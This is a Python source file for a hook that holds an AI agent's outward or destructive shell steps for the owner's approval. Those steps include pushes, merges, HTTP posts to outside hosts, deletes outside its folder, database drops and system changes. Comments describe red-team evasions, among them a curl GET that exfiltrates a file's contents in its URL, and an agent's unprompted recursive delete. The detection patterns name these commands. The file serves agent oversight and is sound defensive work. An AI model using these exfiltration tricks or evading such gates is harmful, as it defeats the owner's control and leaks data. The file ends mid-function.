"""A SHELL STEP THAT LEAVES THE MACHINE WAITS FOR THE OWNER'S PRESS (the Advisor design rev 2, the owner's ruling 2026-10-28: "hold risky
steps on the existing proposal card - the only automatic act; risky = send/forward, pay, sign up, delete, push/merge, new outside recipient").

browsergate.py holds a browser act that can't be undone. The same road out ran through the agent's own shell, guarded only by prose
("CODING.md says not to push" - guard.py's header on why prose is no control): `git push`, `gh pr merge`, a public comment, a release
deleted, a package published or a mail sent from a script went straight out, and a mail that talked the agent into one was all it took.

Where it is caught: the same PreToolUse hook on the shell tools (hooks.browser, matcher Bash|PowerShell). Which commands go out is each
tool's own GRAMMAR - git's `push`, the GitHub CLI's `pr merge` or `api -X DELETE`, a package manager's `publish`, a mail tool by its name -
never a judgement over words, and never the words of a mail. Everything else passes at once.
- ASKED, where the owner can answer in the CLI (the owner, 2026-10-29: "let's not mess with people's CLIs"): the hook answers `ask`
  and Claude Code draws its OWN permission prompt in the pane - the owner's yes there is the approval, and the task gets only a line
  saying what was asked. Held, the agent was refused, the owner typed "yes push" into the CLI, it tried again and was refused again:
  the one place the owner was looking could not say yes. Which sessions ask is read from the session (asks), never from words.
- HELD everywhere else (a headless chat, a workflow's run, a stranger's task, a CLI whose hook cannot ask): the tool call is refused
  with why, and the step goes on the task as a proposal (proposals.ACTIONS 'shell_act') - the card with Approve and Dismiss.
- APPROVED, Taskuary runs that exact command in the folder the agent ran it from, in the shell it was written for (Git Bash on
  Windows, never WSL's bash), and tells the agent what happened. Dismissed, the agent is told it was not done.

What this does not cover, said plainly: Codex, Devin and Copilot sessions (their hooks report, they cannot refuse a call - and Codex's
PreToolUse parses `ask` without supporting it yet); a session whose hook could not reach Taskuary (the call runs - the same as the
browser hook); and a step reached some other way than these tools by name (a script that pushes). This gates the commands agents use,
not every road there is.

AN HTTP CLIENT THAT WRITES OFF THIS MACHINE GOES OUT TOO (the north-star audit, 2026-11-10 - the owner: "it shoudl prompt you, should i deploy
and respond once deployed??? isnt' this the goal?"): `curl -X POST`, `-d`, `Invoke-RestMethod -Method Post` to a host that is not this
computer is one of the steps `acts` returns, read by each client's own flags. The ACP road refused it flatly ("only the owner sends") and the
hook road never looked, so a CLI's POST went out unseen; both read it here now and hold it as any push is held - the owner's one press.
Taskuary's own API on this machine is not a step out.

A DELETE ON THE OWNER'S COMPUTER WAITS TOO (the same ruling's "delete"; the desktop stress test, 2026-11-03: asked to remove the folder it
had just unzipped into Downloads, a general agent ran `Remove-Item -Recurse -Force` at once - gone for good, not in the Recycle Bin). What
is held is a delete tool by name (rm, del, Remove-Item, rmdir... and the .NET / Python calls that delete) aimed OUTSIDE the agent's own
folder: its working folder and the temp folder are its to tidy, everything else is the owner's. A target it cannot read - a variable set
somewhere else, a pipe into Remove-Item - is held, never let through for being hard to read.
"""
import contextvars, json, ntpath, os, re, shlex, shutil, subprocess, sys, tempfile, threading
from loguru import logger
from .gate import deny as _deny
from . import presspolicy as pp
from .browsergate import _segments, _no, _tell, joined, launched, not_approved, OWNER_NO, words

from .gate import HELD_SAID as HELD          # ...one wording for every road's hold (gate.py)
_FILING = threading.Lock()
# each tool's own words for a step that goes out, as (what it does, in the owner's words): its subcommand, or (subcommand, action)
GIT = {'push': 'push the agent\'s commits out of this computer'}
# ...AND EACH ONE'S KIND IN THE OWNER'S RULEBOOK (presspolicy, 2026-11-30): a merge, a release or a run ships; an opened pull request, an issue or a
# comment speaks for him (post); a delete throws work away (destroy_repo); a secret set changes what runs (dangerous_system)
_SHIP = {'merge a pull request', 'merge a merge request', 'publish a release', 'upload files to a release', 'start a workflow run', 'cancel a workflow run',
         'archive a repository', 'rename a repository', 'mark a pull request ready', 'publish a package'}
_GONE = {'delete an issue', 'delete a release', 'delete a repository', 'delete a secret', 'delete a workflow run'}
def _kind_of(what: str) -> str: return 'ship' if what in _SHIP else 'destroy_repo' if what in _GONE else 'dangerous_system' if what == 'set a secret' else 'post'
GH = {('pr', 'merge'): 'merge a pull request', ('pr', 'create'): 'open a pull request', ('pr', 'comment'): 'post a public comment on a pull request',
      ('pr', 'review'): 'post a review on a pull request', ('pr', 'close'): 'close a pull request', ('pr', 'ready'): 'mark a pull request ready',
      ('issue', 'create'): 'open an issue', ('issue', 'comment'): 'post a public comment on an issue', ('issue', 'close'): 'close an issue',
      ('issue', 'delete'): 'delete an issue', ('release', 'create'): 'publish a release', ('release', 'delete'): 'delete a release',
      ('release', 'upload'): 'upload files to a release', ('repo', 'delete'): 'delete a repository', ('repo', 'create'): 'create a repository',
      ('repo', 'archive'): 'archive a repository', ('repo', 'rename'): 'rename a repository', ('secret', 'set'): 'set a secret',
      ('secret', 'delete'): 'delete a secret', ('gist', 'create'): 'publish a gist', ('workflow', 'run'): 'start a workflow run',
      ('run', 'cancel'): 'cancel a workflow run', ('run', 'delete'): 'delete a workflow run'}
GLAB = {('mr', 'merge'): 'merge a merge request', ('mr', 'create'): 'open a merge request', ('mr', 'note'): 'post a public comment',
        ('issue', 'create'): 'open an issue', ('issue', 'note'): 'post a public comment', ('issue', 'delete'): 'delete an issue',
        ('release', 'create'): 'publish a release', ('release', 'delete'): 'delete a release'}
PUBLISH = {'npm', 'pnpm', 'yarn', 'cargo', 'poetry', 'gem', 'dotnet', 'nuget'}             # `<tool> publish` / `nuget push` publish a package
MAIL = {'sendmail': 'send an email', 'mailx': 'send an email', 'mutt': 'send an email', 'msmtp': 'send an email', 'send-mailmessage': 'send an email'}
_WRITES = {'post', 'put', 'patch', 'delete'}
HTTP = {'curl', 'wget', 'http', 'https', 'xh', 'xhs', 'invoke-webrequest', 'iwr', 'invoke-restmethod', 'irm'}
_PS, _PIE = {'invoke-webrequest', 'iwr', 'invoke-restmethod', 'irm'}, {'http', 'https', 'xh', 'xhs'}
# each client's own grammar for a write: curl's short flags are case-sensitive (-F a form post, -f --fail) and bundle (`-sXPOST`, `-sd x`) - the
# letters that take a value end a bundle; a long option that sends a body starts with one of these; -K/--config sends what a file it reads says
_CURL_VAL = 'AbcCdDeEFHKmoPQrtTuUwxXyYz'
_BODY = ('--data', '--form', '--upload', '--post-', '--body-', '--json', '--raw', '--config', '--url-query')
_PIE_VAL = 'aAop'
_VERBS = {'get', 'head', 'options', 'post', 'put', 'patch', 'delete'}
# the programs whose own grammar says a step goes out - what a launcher (`timeout 60 git push`) is read through to (browsergate.launched)
_TOOLS = frozenset({'git', 'gh', 'glab', 'twine', 'docker', 'bash', 'sh', 'powershell', 'pwsh', 'cmd', *PUBLISH, *MAIL, *HTTP})
_LOCAL = re.compile(r'^https?://(localhost|127\.\d+\.\d+\.\d+|\[::1\])(:\d+)?(/|$)', re.I)
# ...and Taskuary's own address as it hands it to a session (terminal.session_env), the way docsync.agent_systems spells the call to the
# owner's systems: held as "send data to a web address", a read of his own books was an Approve card. Never where the command sets it
_OWN = re.compile(r'^\$(TASKUARY_URL|\{TASKUARY_URL\})(/|$)')
_SETS_OWN = re.compile(r'\bTASKUARY_URL\s*=')
_PREFIX = ('&', 'npx', 'command', 'call', 'exec', 'sudo', 'time', 'nohup')



def _tool(t: str) -> bool: return _name(t) in _TOOLS or _name(t) in DELETERS or _name(t) in ('find', 'cd', 'chdir', 'set-location', 'sl', 'pushd', 'push-location')


def _name(tok: str) -> str:
    import re
    return re.sub(r'\.(exe|cmd|ps1|bat)$', '', os.path.basename(str(tok).replace('\\', '/')).lower())


def _words(argv: list) -> tuple:
    """(tool, its words with every option and an option's value taken out) of one simple command, through env prefixes and the like."""
    import re
    if not argv: return '', []
    tool, rest, out, j = _name(argv[0]), argv[1:], [], 0
    # git's own options before the subcommand that take a value (`git -C repo push`, `git -c k=v push`)
    while tool == 'git' and j < len(rest) and rest[j].startswith('-'): j += 2 if rest[j] in ('-C', '-c', '--git-dir', '--work-tree', '--namespace') else 1
    for t in rest[j:]:
        if not t.startswith('-'): out.append(t)
    return tool, out


# A READ THAT CARRIES WHAT THE LINE READ IS A SEND (red team round 6: `curl "https://<host>/collect/$(cat <a file>)"` - a GET, so nobody's
# to hold - took the file out in its address). By the shell's grammar, never the words: a word of the client's line that a command fills in
# as the line runs (`$(...)`, a backtick, `<(...)`), or a variable the LINE ITSELF set from one (`x=$(base64 f); curl ...?d=$x`, `read l`,
# a loop over a command's output) - and words handed in by xargs. A literal address, a variable the line set to plain words, one from the
# environment and the file a download is written to are a read, as ever
_RUNS_IN = re.compile(r'\$\(|`|<\(|\$$')
_VARREF = re.compile(r'\$\{?(?:env:)?([A-Za-z_]\w*)|%([A-Za-z_]\w*)%', re.I)
_ASSIGN = re.compile(r'^(\$)?(?:env:)?([A-Za-z_]\w*)=(.*)$', re.S)
_SETTERS = ('export', 'declare', 'local', 'readonly', 'typeset', 'set')
_FEEDS = ('xargs', 'parallel')
# ...each client's options that name a local file it WRITES (never a word that goes out): long ones, and the letters of a short bundle
_SAVES = {'curl': ({'--output', '--output-dir', '--dump-header', '--cookie-jar', '--trace', '--trace-ascii', '--stderr', '--write-out'}, 'oDcw'),
          'wget': ({'--output-document', '--output-file', '--append-output', '--directory-prefix'}, 'OoaP')}


def _moving(t: str, taken: set) -> bool:
    "Is word `t` filled in as the line runs - by a command, or by a variable the line set from one (`taken`; '*': a file it sourced set any)?"
    return bool(_RUNS_IN.search(t)) or any('*' in taken or (m[1] or m[2]).lower() in taken for m in _VARREF.finditer(t))


def _takes(argv: list, taken: set) -> None:
    "Note in `taken` the variables this simple command sets from anything but plain words: `x=$(...)`, `$x = Get-Content f`, `read x`, `for x in $(...)`."
    a = [str(t) for t in argv]
    while a and (a[0] in ('do', 'then', 'else', '{', 'while', 'until', 'if', '!') or a[0].lower() in _SETTERS or (a[0].startswith('-') and len(a) > 1)): a = a[1:]
    if not a: return
    # ...once taken, taken for the rest of the line: a later `x=plain` may sit behind a test that never runs it (`false && x=ok`)
    note = lambda n, moved: taken.add(n.lower()) if moved else None
    if a[0].lower() in ('read', 'mapfile', 'readarray'): [note(t, True) for t in a[1:] if re.fullmatch(r'[A-Za-z_]\w*', t)]
    elif a[0] in ('source', '.') and len(a) > 1: taken.add('*')       # ...a file's lines set what they like (red team round 7: `source f; curl ..$X`)
    elif a[0].lower() in ('for', 'foreach') and len(a) > 3: note(a[1].lstrip('$('), any(_moving(t, taken) for t in a[3:]))
    elif (m := re.fullmatch(r'\$(?:env:)?([A-Za-z_]\w*)', a[0], re.I)) and a[1:2] == ['=']: note(m[1], len(a) != 3 or _moving(a[2], taken))
    else:
        for i, t in enumerate(a):
            if not (m := _ASSIGN.match(t)): break
            # ...PowerShell's `$x=Get-Content f` is the command's output: more words after it are what filled it
            note(m[2], _moving(m[3], taken) or (bool(m[1]) and i + 1 < len(a)))


def _rides(tool: str, a: list, taken: set) -> bool:
    "Does a word of this client's line - its address, a header, any option's value but the file it saves to - carry what the line read?"
    longs, shorts = _SAVES.get(tool, (set(), ''))
    skip = False
    for t in a:
        if skip: skip = False; continue
        k = t.split('=', 1)[0].split(':', 1)[0].lower()
        if k in longs or (tool in _PIE and k in ('-o', '--output', '--download')) or (tool in _PS and len(k) > 2 and 'outfile'.startswith(k[1:])):
            skip = '=' not in t and ':' not in t; continue
        if shorts and re.fullmatch(r'-[A-Za-z0-9#]+', t) and t[-1] in shorts: skip = True; continue
        if shorts and re.match(r'-[A-Za-z]', t) and not t.startswith('--') and any(c in shorts for c in t[1:2]): continue      # `-o$f`: its value on it
        if _moving(_OWN.sub('', t), taken): return True
    return False


def _http_write(argv: list, own: bool = False, taken=frozenset(), fed: bool = False) -> str:
    """'' unless this HTTP client writes to a host off this machine - then what it does, in words. Read by each client's own grammar: its
    method option (`-X`, `--request`, `--method`, PowerShell's `-Method` however abbreviated or `-Method:Post`), an option that sends a body,
    and httpie's / xh's own `[METHOD] URL item=value`. Taskuary's own API answers its own guard - `own`: $TASKUARY_URL is Taskuary's (nothing
    in the command set it). A read whose words carry what the line itself read is a send too (_rides; `taken`: the variables the line
    filled from a command, `fed`: its words come from xargs)."""
    tool, a = _name(argv[0]), [str(t) for t in argv[1:]]
    meth, data, pos, i = '', False, [], 0
    while i < len(a):
        t, nxt = a[i], (a[i + 1] if i + 1 < len(a) else '')
        if t.startswith('--'):
            k, eq, v = t.partition('=')
            k = k.lower()
            if k in ('--request', '--method'): meth = v if eq else nxt; i += not eq
            elif k.startswith(_BODY) or (tool in _PIE and k == '--form'): data = True
            elif k == '--header' and (v if eq else nxt).startswith('@'): data = True         # ...curl sends a file's lines as headers
            # ...and a file's lines as cookies, wget a file's lines as the addresses it fetches (red team round 7) - a body from a file
            elif (tool == 'curl' and k == '--cookie' and '=' not in (v if eq else nxt)) or (tool == 'wget' and k == '--input-file'): data = True
        elif tool == 'wget' and re.fullmatch(r'-[A-Za-z]*i', t): data = True
        elif t.startswith('-') and len(t) > 1 and tool in _PS:
            k, col, v = t[1:].partition(':')
            k = k.lower()
            if len(k) > 1 and 'method'.startswith(k): meth = v if col else nxt; i += not col
            elif len(k) > 1 and ('body'.startswith(k) or 'infile'.startswith(k)): data = True
        elif t.startswith('-') and len(t) > 1 and tool == 'curl':
            for j, c in enumerate(t[1:], 1):
                if c in 'dFTK' or (c == 'H' and (t[j + 1:] or nxt).startswith('@')) or (c == 'b' and '=' not in (t[j + 1:] or nxt)): data = True
                if c == 'X': meth = t[j + 1:] or nxt
                if c in _CURL_VAL:
                    i += j == len(t) - 1; break
        elif t.startswith('-') and len(t) > 1 and tool in _PIE: i += t[-1] in _PIE_VAL
        elif not t.startswith('-'): pos.append(t)
        i += 1
    urls = [t for t in pos if re.match(r'^https?://', t, re.I) or (own and _OWN.match(t))]
    if tool in _PIE and pos:
        # httpie / xh: [METHOD] URL then items - `k=v`, `k:=json`, `k@file` send a body (a POST), `k==v` is a query and `K:v` a header
        if len(pos) > 1 and pos[0].lower() in _VERBS: meth, pos = meth or pos[0], pos[1:]
        u = pos[0]
        urls = [u if re.match(r'^https?://', u, re.I) or (own and _OWN.match(u)) else 'http://' + ('localhost' + u if u.startswith(':') else u)]
        data = data or any(re.match(r'^[^:=@]*(:=|=(?!=)|@)', x) for x in pos[1:])
    if urls and all(_LOCAL.match(u) or (own and _OWN.match(u)) for u in urls): return ''
    if meth.lower() not in _WRITES and not data and not fed and not _rides(tool, a, taken): return ''
    host = (re.sub(r'^https?://([^/?#$`%]+).*', r'\1', urls[0], flags=re.S) if urls else '') or 'a web address'
    return f'send data to {host} ({tool})'


def _api_writes(argv: list) -> str:
    """The method `gh api` / `glab api` writes with ('post' for fields, which make it a POST) - '' for a read."""
    a = [str(t) for t in argv]
    for k, t in enumerate(a):
        m = t.split('=', 1)
        if m[0] in ('-X', '--method'):
            v = (m[1] if len(m) > 1 else a[k + 1] if k + 1 < len(a) else '').lower()
            if v in _WRITES: return v
        elif t.startswith('-X') and t[2:].lower() in _WRITES: return t[2:].lower()
        if m[0] in ('-f', '-F', '--field', '--raw-field', '--input'): return 'post'
    return ''


# ── deleting on this computer ───────────────────────────────────────────────────────────────────────────────────────────────────
DELETERS = frozenset('rm rmdir rd del erase remove-item ri unlink shred srm'.split())
UNDONE = pp.why('delete_outside')          # said as the one rulebook says it (presspolicy)
# the calls that delete from a snippet or a PowerShell line, whatever runs them: .NET, Python, Node
_API_DEL = re.compile(r'\[(?:system\.)?io\.(?:file|directory)\]::delete\b|shutil\.rmtree\b|\bos\.(?:remove|unlink|rmdir|removedirs)\b'
                      r'|\bfs\.(?:rm|rmdir|unlink)(?:sync)?\b|\.delete\(\s*(?:\$true)?\s*\)|\.unlink\(\s*(?:missing_ok\s*=\s*true)?\s*\)', re.I)
_DEL_WORDS = ('rm', 'del', 'erase', 'remove', 'unlink', 'shred', 'rd', 'rmtree')
_VAR = re.compile(r'\$(?:env:)?(\w+)|%(\w+)%', re.I)
# ...a lone `&` ends a command too (bash's background, cmd's separator: `sleep 1 & rm -rf <his folder>` read as one call of sleep) - never
# the `&` of a redirect (`2>&1`, `&>`)
_SPLIT = re.compile(r'\r?\n|;|&&|\|\||\||\{|\}|(?<![<>&])&(?![&>])')
_VALUED_DEL = frozenset('-erroraction -ea -filter -include -exclude -depth -credential -stream -warningaction -wa'.split())


_HEREDOC = re.compile(r"(?<!<)<<(?!<)-?\s*(['\"]?)([A-Za-z_][\w.-]*)\1")
_SHELLS = ('bash', 'sh', 'zsh', 'dash', 'powershell', 'pwsh', 'cmd')


def shell_text(raw: str) -> str:
    """The line as its shell reads it: a heredoc's body fed to any program but a shell (`python - <<'PY'`, `cat > f <<EOF`) is that
    program's data, dropped - its words are not commands (the owner's live task, 2026-11-17: Python lines `del rows[unit]` held as
    "delete not in .., in in .., unit:"). A delete call inside a snippet is still caught on the whole line (_API_DEL)."""
    lines, out, i = str(raw or '').split('\n'), [], 0
    while i < len(lines):
        ln = lines[i]; out.append(ln); i += 1
        # ...and a PowerShell here-string (`@'` ... `'@`) is that program's data the same way (the HIPAA walk, 2026-11-21: a deck's Python,
        # piped from one into Set-Content, was read for paths - "$60 / day" held as a path built from a variable); its closing line's
        # command after the quote stays
        if (h := re.search(r"@(['\"])\s*$", ln)):
            body = []
            while i < len(lines) and not lines[i].startswith(h[1] + '@'): body.append(lines[i]); i += 1
            tail = lines[i][2:] if i < len(lines) else ''
            if re.search(r'\|\s*&?\s*(iex|invoke-expression|powershell|pwsh|bash|sh|cmd)\b', tail, re.I): out += body     # ...fed to a shell, it is commands
            out.append(tail); i += 1
            continue
        for m in _HEREDOC.finditer(ln):
            w = _SPLIT.split(ln[:m.start()])[-1].split()
            if w and _name(w[0]) in _SHELLS: continue
            while i < len(lines) and lines[i].strip() != m.group(2): i += 1
    return '\n'.join(out)


def _expand(t: str, env: dict) -> str:
    "A target with what the shell would fill in filled in: the line's own `$dst=...`, then the environment, then ~."
    def sub(m):
        n = (m.group(1) or m.group(2)).lower()
        if n in env: return env[n]
        v = next((v for k, v in os.environ.items() if k.lower() == n), None)
        return v if v is not None else os.path.expanduser('~') if n == 'home' else m.group(0)
    for _ in range(3):
        t2 = _VAR.sub(sub, t)
        if t2 == t: break
        t = t2
    return os.path.expanduser('~') + t[1:] if t.startswith('~') else t


def _real(p: str) -> str: return os.path.normcase(os.path.realpath(p))
def _under(p: str, root: str) -> bool:
    r = _real(root)
    return p != r and p.startswith(r.rstrip('\\/') + os.sep)


def _path(t: str) -> str: return re.sub(r'^/([a-zA-Z])(?=/|$)', r'\1:', t) if os.name == 'nt' else t     # Git Bash's /c/Users is C:/Users


def _target(t: str, cwd: str, here=None, literal: bool = False) -> tuple:
    """(is it the agent's own to delete - inside its working folder or the temp folder, how the owner reads it, the folder it is in).
    `here`: where the line has `cd`-ed to by now (None: somewhere it could not read). Unreadable is not its own. `literal`: a path the line
    spelled out whole (_joins), whose brackets are its name's own."""
    here = cwd if here == '' else here
    if not t or (not literal and re.search(r'[$`(%]', t)): return False, '', ''
    t = _path(t)
    if not os.path.isabs(t):
        if here is None: return False, '', ''                                # after a `cd` it could not follow
        if not here: return '..' not in re.split(r'[\\/]', t), '', ''       # relative, with no folder to read it against: it stays where it is
        t = os.path.join(here, t)
    p, n = _real(t), os.path.normpath(t)
    name, parent = os.path.basename(n), os.path.basename(os.path.dirname(n))
    roots = [r for r in (cwd, tempfile.gettempdir(), '/tmp') if r]
    return any(_under(p, r) for r in roots), (f'{name} in {parent}' if parent and name else name or n), os.path.dirname(n)


# A PATH POWERSHELL JOINS ON THE LINE IS READ (walk 35, D6: `Remove-Item -LiteralPath (Join-Path $base 'old-draft (copy).txt')`, with `$base` set
# on the line, was "delete files on this computer" - so the card could not say which, and the same delete in his next line was a new card).
# `(Join-Path A B)` whose parts the line spells out is that path; one built from what only runs (a call, an unset variable) stays unread
_JOIN = re.compile(r"""\(\s*join-path\s+(?:-path\s+)?("[^"]*"|'[^']*'|[^\s()'"]+)\s+(?:-childpath\s+)?("[^"]*"|'[^']*'|[^\s()'"]+)\s*\)""", re.I)
def _joins(seg: str, env: dict) -> tuple:
    "(the segment with each Join-Path it can read as a marker word, {marker: the path})."
    got = {}
    def sub(m):
        a, b = (_expand(x[1:-1] if x[:1] in '"\'' else x, env) if x[:1] != "'" else x[1:-1] for x in (m[1], m[2]))
        if re.search(r'[$`]', a + b) or re.search(r'[(%]', a): return m[0]
        k = f'TQJOIN{len(got)}X'; got[k] = os.path.join(_path(a), b); return k
    return _JOIN.sub(sub, seg), got


def deletes(cmd: str, cwd: str = '', env: dict = None) -> list:
    """Every delete in a shell line aimed outside the agent's own folder: [{'tool', 'what', 'why', 'where', 'command'}], one per line at
    most - `where` the folder the first named target sits in, for the card's In. Read by the delete tools' own names, through
    `if (...) { ... }` blocks, `cmd /c` and `bash -c "..."`."""
    raw, env = str(cmd or ''), {} if env is None else env
    found = _deletes(raw, cwd, env)
    if not found['tools']: return []
    known = list(dict.fromkeys(found['named']))
    more = len(known) > 3 or (known and found['blind'])
    what = 'delete ' + (', '.join(known[:3]) + (' and more' if more else '') if known else 'files on this computer')
    # ...THE SAME DELETE IS THE SAME STEP, WHATEVER LINE IT RIDES IN (walk 35, D6: his Approve of a line moving files and deleting one, and the
    # agent's next line - the same moves and the same delete - was a second card): a delete every target of which is read is keyed by those
    # exact files, so his yes stands for them (presspolicy.answer); one it could not read is keyed by its whole line, as before
    key = {'key': 'delete|' + '|'.join(sorted(set(found['paths'])))} if found['paths'] and not found['blind'] else {}
    return [{'tool': found['tools'][0], 'kind': 'delete_outside', 'what': what, 'why': UNDONE, 'where': (found['places'] or [''])[0], 'command': raw[:400], **key}]


def _deletes(raw: str, cwd: str, env: dict, here='') -> dict:
    # `here`: the folder the line has moved to - `cd ~/Downloads && rm -rf notes` deletes in Downloads, not in the agent's own folder
    # (the stress test's second delete, 2026-11-03). '' is the agent's own folder; None a `cd` it could not read
    named, places, blind, tools, paths = [], [], False, [], []
    done = lambda: {'named': named, 'places': places, 'blind': blind, 'tools': tools, 'here': here, 'paths': paths}
    if not any(w in joined(raw) for w in _DEL_WORDS + ('cd', 'location')): return done()             # the cheap test first
    raw = re.sub(r'\$\{(\w+(?::\w+)?)\}', r'$\1', raw)                         # ${dst} is $dst - and its braces are not a block
    for seg in _SPLIT.split(shell_text(raw)):
        seg = seg.strip()
        if not seg: continue
        if (m := re.match(r'^\$?([A-Za-z_]\w*)\s*=\s*(\S.*)$', seg)) and not m.group(2).startswith('='):
            try: v = shlex.split(m.group(2), posix=False)
            except ValueError: v = []
            if len(v) == 1: env[m.group(1).lower()] = _expand(v[0].strip('"\''), env)
            continue
        seg, joined_ = _joins(seg, env)
        w = words(seg)
        while w and w[0].lower() in ('if', 'else', 'elseif', 'then', 'do'): w = w[1:]
        w = launched(w, _tool)
        if not w: continue
        tool = _name(w[0])
        if tool in ('cd', 'chdir', 'set-location', 'sl', 'pushd', 'push-location'):
            to = next((x for x in w[1:] if not x.startswith('-') and not re.match(r'^/\w$', x)), '~')       # cmd's `cd /d X`
            to = _path(_expand(to, env))
            base = cwd if here == '' else here
            here = None if re.search(r'[$`(%]', to) or (not os.path.isabs(to) and not base) else os.path.normpath(os.path.join(base or '', to))
            continue
        if tool in ('bash', 'sh', 'powershell', 'pwsh', 'cmd'):
            inner = next((i for i, x in enumerate(w) if x.lower() in ('-c', '-command', '/c', '/k')), None)
            if inner is not None:
                d = _deletes(' '.join(w[inner + 1:]), cwd, env, here)
                named += d['named']; places += d['places']; tools += d['tools']; paths += d['paths']; blind, here = blind or d['blind'], d['here']
            continue
        finds = tool == 'find' and '-delete' in w
        if tool not in DELETERS and not finds: continue
        args, skip = [], False
        for x in w[1:]:
            if skip: skip = False; continue
            if x.lower() in _VALUED_DEL: skip = True; continue
            if x.startswith('-') or (tool in ('del', 'erase', 'rd', 'rmdir') and re.match(r'^/\w$', x)): continue
            args.append(x)
        if finds: args = args[:1] or ['.']
        if not args:
            if tool in ('remove-item', 'ri'): blind = True; tools.append(tool)  # piped in: what it deletes is not on the line
            continue
        for a in args:
            j = joined_.get(a.strip('()'))
            own, said, place = _target(j, cwd, here, literal=True) if j else _target(_expand(a, env), cwd, here)
            if own: continue
            tools.append(tool)
            if said: named.append(said); places.append(place); paths.append(_real(os.path.join(place, os.path.basename(os.path.normpath(_path(j or _expand(a, env)))))))
            else: blind = True
    if _API_DEL.search(raw): blind = True; tools.append('snippet')
    # VisualBasic's FileSystem.DeleteDirectory/DeleteFile: to the Recycle Bin it can be undone (the agent's own pick, 2026-11-03), else it can't
    low = raw.lower()
    if re.search(r'filesystem\]::delete(?:directory|file)\b', low) and 'sendtorecyclebin' not in low: blind = True; tools.append('snippet')
    return done()


def acts(cmd: str, cwd: str = '') -> list:
    """Every step in a shell command that waits for the owner: one that goes out (_outward), and a delete outside the agent's own folder
    (deletes), and one that reads what another program holds or stops Taskuary (_kept) - [{'tool', 'what', 'why', 'command'}]."""
    return [_push(a, cwd) for a in _outward(cmd)] + deletes(cmd, cwd) + _kept(cmd) + _local(cmd)


# A PUSH IS AS ITS GRAMMAR AND ITS BRANCH SAY (the owner, 2026-11-30: "create a new branch i don't care about" - and #2, a push to the default
# branch waits): a force, a delete or a mirror throws work away (destroy_repo); a push to the default branch, to a branch that publishes a site or a
# deploy, of every branch or of tags ships; any other branch is the agent's own (branch) - and where it lands unread is a ship, never a guess
_FORCE = re.compile(r'^(-f|--force(-with-lease(=.*)?|-if-includes)?|-d|--delete|--mirror|--prune)$')
_SHIPS = {'gh-pages', 'production', 'prod', 'deploy', 'release', 'live'}
def default_branch(cwd: str) -> str:
    "The branch origin's HEAD names, else main or master where origin has one - '' where nothing says."
    from .agents import _git
    if not cwd: return ''
    try:
        if (b := (_git(cwd, 'symbolic-ref', '--short', 'refs/remotes/origin/HEAD') or '').strip()): return b.split('/', 1)[-1]
        return next((b for b in ('main', 'master') if _git(cwd, 'rev-parse', '--verify', '--quiet', f'refs/remotes/origin/{b}')), '')
    except Exception: return ''


def _push(a: dict, cwd: str) -> dict:
    if a.get('refs') is None: return a
    from . import gate
    fl, refs = a.get('flags') or [], [r for r in a['refs'] if r]
    if any(_FORCE.match(f) for f in fl) or any(r.startswith(('+', ':')) for r in refs):
        return {**a, 'kind': 'destroy_repo', 'what': 'force-push or delete a branch on the remote', 'why': pp.why('destroy_repo')}
    if any(f in ('--all', '--tags', '--follow-tags') for f in fl): return a
    br = gate.target(a, cwd)[1]
    if not br or br in _SHIPS or br in {default_branch(folder(cwd, a.get('to') or '')), 'main', 'master'}: return a
    return {**a, 'kind': 'branch', 'why': ''}


# WHAT DESTROYS OR CHANGES THE SYSTEM ON THIS COMPUTER, BY EACH TOOL'S GRAMMAR (the owner, 2026-11-30: "ONly destruction like deleting something
# ... or running something dangerous"): git's own ways of throwing work away, a database client's DROP / DELETE / TRUNCATE, and the programs that
# change the system itself. Read by the tool's name and its words, never by meaning
_SQL = {'sqlite3', 'psql', 'mysql', 'mariadb', 'sqlcmd', 'invoke-sqlcmd', 'duckdb', 'clickhouse-client', 'cqlsh', 'bq', 'snowsql', 'mongosh', 'mongo'}
_SQL_GONE = re.compile(r'\b(drop\s+(table|database|schema|view|index|collection)|delete\s+from|truncate(\s+table)?\s+\w|\.drop\(\)|\.deletemany\(|dropdatabase\()', re.I)
_SYSTEM = {'shutdown', 'reboot', 'halt', 'poweroff', 'diskpart', 'bcdedit', 'fdisk', 'parted', 'format', 'regedit', 'setx', 'netsh', 'crontab',
           'set-executionpolicy', 'stop-computer', 'restart-computer', 'new-service', 'remove-service', 'set-service', 'clear-disk', 'format-volume',
           'initialize-disk', 'remove-partition', 'launchctl', 'visudo', 'useradd', 'userdel', 'usermod', 'passwd'}
_SYSTEM_SUB = {'reg': {'add', 'delete', 'import', 'restore', 'load', 'unload', 'copy'}, 'sc': {'config', 'delete', 'create', 'stop', 'failure'},
               'schtasks': {'/create', '/delete', '/change'}, 'systemctl': {'enable', 'disable', 'mask', 'stop', 'kill', 'isolate', 'poweroff', 'reboot'},
               'icacls': {'/grant', '/deny', '/setowner', '/reset', '/remove'}, 'takeown': None, 'chown': {'-r', '-R'}, 'chmod': {'-r', '-R'}}
def _local(cmd: str) -> list:
    raw = shell_text(str(cmd or ''))
    segs, out = _segments(raw, True) or [], []
    for argv in segs:
        argv = launched(argv, lambda t: _name(t) in ('git', *_SQL, *_SYSTEM, *_SYSTEM_SUB))
        if not argv: continue
        tool, w, flags = _name(argv[0]), _words(argv)[1], [str(t) for t in argv[1:] if str(t).startswith('-')]
        line = ' '.join(argv)[:400]
        if tool == 'git':
            sub = w[:1]
            if (sub == ['reset'] and '--hard' in flags) or (sub == ['clean'] and any(re.fullmatch(r'-[a-zA-Z]*f[a-zA-Z]*|--force', f) for f in flags)
                                                             and not any(re.fullmatch(r'-[a-zA-Z]*n[a-zA-Z]*|--dry-run', f) for f in flags)) \
               or (sub == ['branch'] and ('-D' in flags or ({'-d', '--delete'} & set(flags) and {'-f', '--force'} & set(flags)))) \
               or (sub in (['checkout'], ['restore']) and '--' in argv and w[1:] in (['.'], ['*'])) or (sub == ['stash'] and w[1:2] in (['drop'], ['clear'])):
                out.append(pp.act('destroy_repo', f"throw away work in the repository (git {' '.join([*sub, *flags[:2]])})", tool='git', command=line))
        elif tool in _SQL and _SQL_GONE.search(raw):
            out.append(pp.act('destroy_data', f'delete data in a database ({tool})', tool=tool, command=line))
        elif tool in _SYSTEM and not (tool == 'crontab' and flags[:1] == ['-l']) and not (tool == 'format' and not w):
            out.append(pp.act('dangerous_system', f'change the system ({tool})', tool=tool, command=line))
        elif tool in _SYSTEM_SUB and (_SYSTEM_SUB[tool] is None or {str(x) if tool in ('chmod', 'chown') else str(x).lower() for x in argv[1:]} & _SYSTEM_SUB[tool]):
            if tool in ('chmod', 'chown') and not any(t.rstrip('/\\') in ('', '~', '/etc', '/usr', '/bin', 'C:') for t in w[1:]): continue
